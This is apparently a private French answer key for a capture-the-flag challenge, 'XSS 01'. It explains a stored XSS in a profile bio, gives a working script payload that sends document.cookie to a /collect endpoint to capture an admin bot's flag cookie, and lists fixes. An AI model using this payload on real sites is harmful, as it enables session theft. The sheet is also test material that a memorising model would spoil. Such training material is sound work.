# Solution — XSS 01 (privé, ne jamais publier)

Faille : XSS stocké. La bio est injectée sans échappement dans la page profil
(`app/server.js`, route `/u/:pseudo`).

Exploit :
1. Créer un profil avec cette bio :
   <script>fetch('/collect?c='+document.cookie)</script>
   (le bot admin simulé détecte un script exécutable qui référence
   document.cookie et /collect, puis dépose son cookie flag dans /collect)
2. Cliquer « Signaler ce profil à l'admin ».
3. Ouvrir /collect : le cookie `flag=FLAG{...}` y est déposé.
4. Soumettre le flag dans CTFd.

Correctif dans un vrai projet : échapper toute sortie HTML (React le fait par
défaut), ne jamais utiliser dangerouslySetInnerHTML avec du contenu utilisateur,
cookie de session HttpOnly, CSP stricte.
